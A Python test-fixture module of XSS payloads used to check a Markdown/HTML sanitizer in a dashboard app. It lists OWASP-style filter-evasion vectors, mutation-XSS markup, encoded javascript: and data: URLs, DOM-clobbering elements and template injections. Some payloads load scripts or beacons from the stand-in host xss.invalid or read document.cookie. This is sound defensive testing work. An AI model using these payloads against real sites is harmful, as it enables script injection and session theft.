"""Hostile inputs for Markdown with basic HTML (markdown config.html = "basic").

Shared by tests/test_markdown_html.py (the component tree) and tests/test_markdown_html_browser.py
(a real browser). Every payload is inert outside a browser: scripts call alert() or set
window.__xss, and network payloads point at xss.invalid, a name that never resolves.
"""

XSS_HOST = "xss.invalid"
EVIL = f"https://{XSS_HOST}/x"

# OWASP XSS Filter Evasion Cheat Sheet style vectors (and a few from browser test suites).
OWASP = [
    "<script>alert(1)</script>",
    "<SCRIPT SRC=https://xss.invalid/xss.js></SCRIPT>",
    "<script/xss src=https://xss.invalid/xss.js></script>",
    "<<SCRIPT>alert(1);//\\<</SCRIPT>",
    "<SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>",
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<IMG SRC=\"javascript:alert(1);\">",
    "<IMG SRC=javascript:alert(1)>",
    "<IMG SRC=JaVaScRiPt:alert(1)>",
    "<IMG SRC=`javascript:alert(\"RSnake says, 'XSS'\")`>",
    "<IMG \"\"\"><SCRIPT>alert(1)</SCRIPT>\"\\>",
    "<IMG SRC=# onmouseover=\"alert(1)\">",
    "<IMG SRC= onmouseover=\"alert(1)\">",
    "<IMG onmouseover=\"alert(1)\">",
    "<IMG SRC=/ onerror=\"alert(String.fromCharCode(88,83,83))\"></img>",
    "<img src=x onerror=\"&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041\">",
    "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>",
    "<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041>",
    "<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>",
    "<IMG SRC=\"jav\tascript:alert(1);\">",
    "<IMG SRC=\"jav&#x09;ascript:alert(1);\">",
    "<IMG SRC=\"jav&#x0A;ascript:alert(1);\">",
    "<IMG SRC=\"jav&#x0D;ascript:alert(1);\">",
    "<IMG SRC=java\x00script:alert(1)>",
    "<IMG SRC=\" &#14;  javascript:alert(1);\">",
    "<SCRIPT/XSS SRC=\"https://xss.invalid/xss.js\"></SCRIPT>",
    "<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert(1)>",
    "<SCRIPT/SRC=\"https://xss.invalid/xss.js\"></SCRIPT>",
    "<iframe src=https://xss.invalid/x <",
    "<SCRIPT SRC=//xss.invalid/.j>",
    "<IMG SRC=\"`<javascript:alert>`('XSS')\"",
    "<STYLE>li {list-style-image: url(\"javascript:alert(1)\");}</STYLE><UL><LI>XSS</br>",
    "<IMG SRC='vbscript:msgbox(\"XSS\")'>",
    "<IMG LOWSRC=\"javascript:alert(1)\">",
    "<BGSOUND SRC=\"javascript:alert(1);\">",
    "<BR SIZE=\"&{alert(1)}\">",
    "<LINK REL=\"stylesheet\" HREF=\"javascript:alert(1);\">",
    "<LINK REL=\"stylesheet\" HREF=\"https://xss.invalid/xss.css\">",
    "<STYLE>@import'https://xss.invalid/xss.css';</STYLE>",
    "<META HTTP-EQUIV=\"Link\" Content=\"<https://xss.invalid/xss.css>; REL=stylesheet\">",
    "<STYLE>BODY{-moz-binding:url(\"https://xss.invalid/xssmoz.xml#xss\")}</STYLE>",
    "<STYLE>@im\\port'\\ja\\vasc\\ript:alert(1)';</STYLE>",
    "<IMG STYLE=\"xss:expr/*XSS*/ession(alert(1))\">",
    "exp/*<A STYLE='no\\xss:noxss(\"*//*\");xss:ex/*XSS*//*/*/pression(alert(1))'>",
    "<STYLE TYPE=\"text/javascript\">alert(1);</STYLE>",
    "<STYLE>.XSS{background-image:url(\"javascript:alert(1)\");}</STYLE><A CLASS=XSS></A>",
    "<STYLE type=\"text/css\">BODY{background:url(\"javascript:alert(1)\")}</STYLE>",
    "<XSS STYLE=\"behavior: url(xss.htc);\">",
    "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert(1);\">",
    "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=data:text/html base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K\">",
    "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0; URL=https://;URL=javascript:alert(1);\">",
    "<IFRAME SRC=\"javascript:alert(1);\"></IFRAME>",
    "<IFRAME SRC=# onmouseover=\"alert(document.cookie)\"></IFRAME>",
    "<FRAMESET><FRAME SRC=\"javascript:alert(1);\"></FRAMESET>",
    "<TABLE BACKGROUND=\"javascript:alert(1)\">",
    "<TABLE><TD BACKGROUND=\"javascript:alert(1)\">",
    "<DIV STYLE=\"background-image: url(javascript:alert(1))\">",
    "<DIV STYLE=\"background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063\\0072\\0069\\0070\\0074\\003a\\0061\\006c\\0065\\0072\\0074\\0028.1027\\0058.1053\\0053\\0027\\0029'\\0029\">",
    "<DIV STYLE=\"width: expression(alert(1));\">",
    "<!--[if gte IE 4]><SCRIPT>alert(1);</SCRIPT><![endif]-->",
    "<BASE HREF=\"javascript:alert(1);//\">",
    "<BASE HREF=\"https://xss.invalid/\">",
    "<OBJECT TYPE=\"text/x-scriptlet\" DATA=\"https://xss.invalid/scriptlet.html\"></OBJECT>",
    "<EMBED SRC=\"data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dH A6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcv MjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hs aW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHdpZHRoPSIxOTQiIGhlaWdodD0iMjAw IiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcmlwdCI+YWxlcnQoIlh TUyIpOzwvc2NyaXB0Pjwvc3ZnPg==\" type=\"image/svg+xml\" AllowScriptAccess=\"always\"></EMBED>",
    "<SCRIPT>document.write(\"<SCRI\");</SCRIPT>PT SRC=\"https://xss.invalid/xss.js\"></SCRIPT>",
    "<SCRIPT a=\">\" SRC=\"https://xss.invalid/xss.js\"></SCRIPT>",
    "<A HREF=\"javascript:document.location='https://xss.invalid/'\">XSS</A>",
    "<A HREF=\"http://0x42.0x0000066.0x7.0x93/\">XSS</A>",
    "<A HREF=\"h\ntt\tp://xss.invalid/\">XSS</A>",
    "<svg/onload=alert(1)>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<svg><set attributeName=onmouseover to=alert(1)>",
    "<body onload=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<select autofocus onfocus=alert(1)>",
    "<textarea autofocus onfocus=alert(1)>",
    "<keygen autofocus onfocus=alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>",
    "<video><source onerror=\"alert(1)\">",
    "<audio src=x onerror=alert(1)>",
    "<video poster=javascript:alert(1)//></video>",
    "<object data=\"javascript:alert(1)\">",
    "<iframe srcdoc=\"<script>alert(1)</script>\">",
    "<a href=\"javascript:alert(1)\">click</a>",
    "<a href=\"javascript&colon;alert(1)\">click</a>",
    "<a href=\"&#x6A;avascript:alert(1)\">click</a>",
    "<a href=\" javascript:alert(1)\">click</a>",
    "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">click</a>",
    "<a href=\"https://xss.invalid/\" ping=\"https://xss.invalid/ping\">ping</a>",
    "<form action=\"https://xss.invalid/\"><button formaction=javascript:alert(1)>go</button></form>",
    "<isindex type=image src=1 onerror=alert(1)>",
    "<img srcset=\"https://xss.invalid/a.png 1x\" src=\"data:image/gif;base64,R0lGODlhAQABAAAAACw=\">",
    "<picture><source srcset=\"https://xss.invalid/p.png\"><img src=x></picture>",
    "<div onclick=alert(1) onmouseover=alert(1) onpointerenter=alert(1)>hover me</div>",
    "<div style=\"position:fixed;top:0;left:0;width:100%;height:100%\" onmouseover=alert(1)>overlay</div>",
    "<img src=\"https://xss.invalid/beacon.png\">",
    "<table background=\"https://xss.invalid/bg.png\"><tr><td>x</td></tr></table>",
    "<div style=\"background:url(https://xss.invalid/bg.png)\">bg</div>",
    "<math><maction actiontype=statusline xlink:href=javascript:alert(1)>x</maction></math>",
    "<math href=\"javascript:alert(1)\">CLICKME</math>",
    "<x onclick=alert(1)>custom element</x>",
    "<a href=javascript:alert(1) target=_self>x</a>",
    "\"><script>alert(1)</script>",
    "'><img src=x onerror=alert(1)>",
    "</p><script>alert(1)</script><p>",
    "<a href=\"https://example.com\" onclick=\"alert(1)\" id=\"dashboard-config-store\" name=x>a link</a>",
]

# Mutation XSS: markup whose meaning changes when it is serialized and parsed again.
MUTATION = [
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
    "<noscript><style></noscript><img src=x onerror=alert(1)></style></noscript>",
    "<svg></p><style><a id=\"</style><img src=1 onerror=alert(1)>\">",
    "<svg><style><img src=x onerror=alert(1)></style></svg>",
    "<math><style><img src=x onerror=alert(1)></style></math>",
    "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;/mglyph&gt;&lt;img&Tab;src=1&Tab;onerror=alert(1)&gt;\">",
    "<math><mtext><table><mglyph><style><math><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>",
    "<math><mi><mglyph><svg><mtext><textarea><path id=\"</textarea><img onerror=alert(1) src=1>\">",
    "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>",
    "<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
    "<svg><a xlink:href=\"javascript:alert(1)\"><text x=20 y=20>XSS</text></a></svg>",
    "<svg><use href=\"data:image/svg+xml;base64,PHN2ZyBpZD0neCcgeG1sbnM9J2h0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnJz48ZW1iZWQgaHJlZj0namF2YXNjcmlwdDphbGVydCgxKScvPjwvc3ZnPg==#x\"></use></svg>",
    "<table><td><svg><desc><img src=x onerror=alert(1)></desc></svg></td></table>",
    "<p><svg><style>*{}</style><img src=x onerror=alert(1)></svg></p>",
    "<select><template><style><img src=x onerror=alert(1)></style></template></select>",
    "<template><img src=x onerror=alert(1)></template>",
    "<template><script>alert(1)</script></template>",
    "<div><template shadowrootmode=open><img src=x onerror=alert(1)></template></div>",
    "<!--<!--x--><img src=x onerror=alert(1)>-->",
    "<!-- --!><img src=x onerror=alert(1)> -->",
    "<!--><img src=x onerror=alert(1)>-->",
    "<!---><img src=x onerror=alert(1)>-->",
    "<!--a--!>--><img src=x onerror=alert(1)>",
    "<!-- <!-- nested --> --><script>alert(1)</script>",
    "<![CDATA[<img src=x onerror=alert(1)>]]>",
    "<div><![CDATA[</div><img src=x onerror=alert(1)>]]></div>",
    "<?xml-stylesheet href=\"javascript:alert(1)\"?><b>pi</b>",
    "<xmp><img src=x onerror=alert(1)></xmp>",
    "<noembed><img src=x onerror=alert(1)></noembed>",
    "<noframes><img src=x onerror=alert(1)></noframes>",
    "<iframe><img src=x onerror=alert(1)></iframe>",
    "<textarea><img src=x onerror=alert(1)></textarea>",
    "<title><img src=x onerror=alert(1)></title>",
    "<style><img src=x onerror=alert(1)></style>",
    "<plaintext><img src=x onerror=alert(1)>",
    "<a><table><a></table><img src=x onerror=alert(1)>",
    "<b><table><b></table><img src=x onerror=alert(1)></b>",
    "<p id=\"<img src=x onerror=alert(1)>\">attribute text</p>",
    "<abbr title=\"</abbr><img src=x onerror=alert(1)>\">ab</abbr>",
    "<details><summary>s</summary><img src=x onerror=alert(1)></details>",
    "<div class=\"md-callout-info\"><svg><p><style><img src=x onerror=alert(1)></p></svg></div>",
]

# Link and image URLs, entity- and whitespace-encoded. None of these may survive as an href or src.
BAD_URLS = [
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    " javascript:alert(1)",
    "javascript :alert(1)",
    "\tjavascript:alert(1)",
    "java\tscript:alert(1)",
    "java\nscript:alert(1)",
    "java\rscript:alert(1)",
    "java\x00script:alert(1)",
    "\x01javascript:alert(1)",
    "\x0ejavascript:alert(1)",
    "javascript\u2028:alert(1)",
    "java\u200bscript:alert(1)",
    "\ufeffjavascript:alert(1)",
    "ｊａｖａｓｃｒｉｐｔ:alert(1)",
    "javascript&colon;alert(1)",
    "&#106;avascript:alert(1)",
    "&#x6A;avascript:alert(1)",
    "&#0000106;&#0000097;vascript:alert(1)",
    "jav&#x09;ascript:alert(1)",
    "jav&#x0A;ascript:alert(1)",
    "jav&#x0D;ascript:alert(1)",
    "jav&Tab;ascript:alert(1)",
    "jav&NewLine;ascript:alert(1)",
    "%6Aavascript:alert(1)",
    "javascript%3Aalert(1)",
    "vbscript:msgbox(1)",
    "VBScript:msgbox(1)",
    "vb\tscript:msgbox(1)",
    "livescript:alert(1)",
    "mocha:alert(1)",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "data:text/html,<script>alert(1)</script>",
    "DATA:text/html,<script>alert(1)</script>",
    "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIG9ubG9hZD0iYWxlcnQoMSkiLz4=",
    "data:application/javascript,alert(1)",
    "file:///etc/passwd",
    "ftp://xss.invalid/x",
    "blob:https://xss.invalid/x",
    "filesystem:https://xss.invalid/x",
    "about:blank",
    "intent://xss.invalid#Intent;end",
    "ws://xss.invalid/",
    "//xss.invalid/x",
    "/\\xss.invalid/x",
    "\\\\xss.invalid\\x",
    "https:xss.invalid",
    "https:/xss.invalid",
    "https:///xss.invalid",
    "https://",
    "https://xss.invalid/a b",
    "https://xss.invalid/\"onmouseover=\"alert(1)",
    "mailto:",
    "relative/path",
    "./relative",
    "../up",
    "#fragment",
    "?query=1",
]

GOOD_LINKS = [
    "https://example.com/a?b=1&c=2",
    "http://example.com",
    "mailto:ops@example.com",
    "/dashboard/global/sales?region=west#top",
]

# Tiny real images (1x1), so the magic-number check passes.
PNG = ("data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kg"
       "AAAABJRU5ErkJggg==")
GIF = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"
JPEG = "data:image/jpeg;base64,/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAP//////////////////////////////////////////////////////////////////////////////////////wAALCAABAAEBAREA/8QAFAABAAAAAAAAAAAAAAAAAAAAA//EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AN//Z"
WEBP = "data:image/webp;base64,UklGRhoAAABXRUJQVlA4TA0AAAAvAAAAEAcQERGIiP4HAA=="
GOOD_IMAGES = [PNG, GIF, JPEG, WEBP]

BAD_IMAGES = [
    "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIG9ubG9hZD0iYWxlcnQoMSkiLz4=",
    "data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>",
    "data:image/png;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+",            # an SVG labelled PNG
    GIF.replace("image/gif", "image/png"),                                 # a GIF labelled PNG
    "data:image/png,iVBORw0KGgo=",                                         # not base64
    "data:image/png;base64,iVBORw0KGgo*AAAA",                              # invalid base64
    "data:image/png;base64,iVBORw0KGgoAAA",                                # truncated (not a multiple of 4)
    "data:image/png;charset=utf-8;base64,iVBORw0KGgoAAAANSUhEUg==",        # parameters
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "data:image/x-icon;base64,AAABAAEAAQEAAAEAIAAwAAAAFgAAACgAAAABAAAAAgAAAAEAIAAAAAAA",
    "https://xss.invalid/beacon.png",
    "http://xss.invalid/beacon.png",
    "//xss.invalid/beacon.png",
    "/assets/logo.png",
    "s3://bucket/analyst/modules/x/image.png",
    "javascript:alert(1)",
]

# DOM clobbering: named and id'd elements that would shadow document / window properties.
CLOBBER = [
    "<img name=getElementById src=\"" + PNG + "\">",
    "<form name=cookie><input name=domain></form>",
    "<a id=location href=\"https://example.com\">x</a>",
    "<a id=defaultView name=defaultView href=\"https://example.com\">x</a>",
    "<div id=\"__proto__\">p</div>",
    "<div id=\"dashboard-config-store\">collides with a Dash component id</div>",
    "<img id=\"_dash-app-content\" src=\"" + PNG + "\">",
    "<embed name=embeds><object name=forms id=body>",
    "<iframe name=top></iframe><iframe name=self></iframe>",
    "<a id=CONFIG><a id=CONFIG name=url href=\"https://example.com\">",
    "<section id=x name=y data-x=1 data-dash-is-loading=true aria-hidden=true role=dialog tabindex=0 "
    "contenteditable=true draggable=true hidden accesskey=x>attrs</section>",
]

# Classes outside the vocabulary (and ways of smuggling them).
CLASS_INJECTION = [
    "<div class=\"md-callout-info btn btn-danger position-fixed top-0 start-0 w-100 h-100\">overlay</div>",
    "<div class=\"d-none\">hidden</div>",
    "<div class=\"modal show d-block\">fake dialog</div>",
    "<div class=\"visually-hidden\">hidden</div>",
    "<span class=\"MD-BADGE\">case</span>",
    "<span class=\"md-badge&#x20;btn\">entity space</span>",
    "<span class=\"md-badge\u00a0btn\">nbsp</span>",
    "<span class=\"md-badge\tbtn\nalert\">tab newline</span>",
    "<span class=\"md-cols-2 md-cols-2 md-cols-2\">dupes</span>",
    "<span class=\"stratabi-md stratabi-md-html dash-graph\">internal classes</span>",
    "<span class='md-badge\" onclick=\"alert(1)'>quote breakout</span>",
    "<span class=md-badge class=btn>two class attributes</span>",
    "<span className=\"btn\" CLASS=\"md-muted\">react prop name</span>",
    "```js class=\"btn\"\ncode\n```",
]


def deep(n: int, tag: str = "div") -> str:
    return f"<{tag}>" * n + "deep" + f"</{tag}>" * n


# Template data: values from data rows that try to add markup.
TEMPLATE_DATA = {
    "img": "<img src=x onerror=alert(1)>",
    "script": "<script>alert(1)</script>",
    "quote": "\" onmouseover=\"alert(1)",
    "squote": "' onmouseover='alert(1)",
    "close": "</span><img src=x onerror=alert(1)><span>",
    "comment": "<!--",
    "entity": "&lt;script&gt;alert(1)&lt;/script&gt;",
    "js": "javascript:alert(1)",
    "cls": "md-badge\" id=\"x",
    "num": 1234.5,
    "none": None,
}
TEMPLATE = (
    "<div class=\"md-callout-info\"><span class=\"md-badge\">{img}</span> {script} {close} {comment}</div>\n\n"
    "<abbr title=\"{quote}\">q</abbr> <abbr title='{squote}'>s</abbr> <a href=\"{js}\">j</a> "
    "<span class=\"{cls}\">c</span>\n\n"
    "**{num:,.1f}** · {entity} · {none}"
)
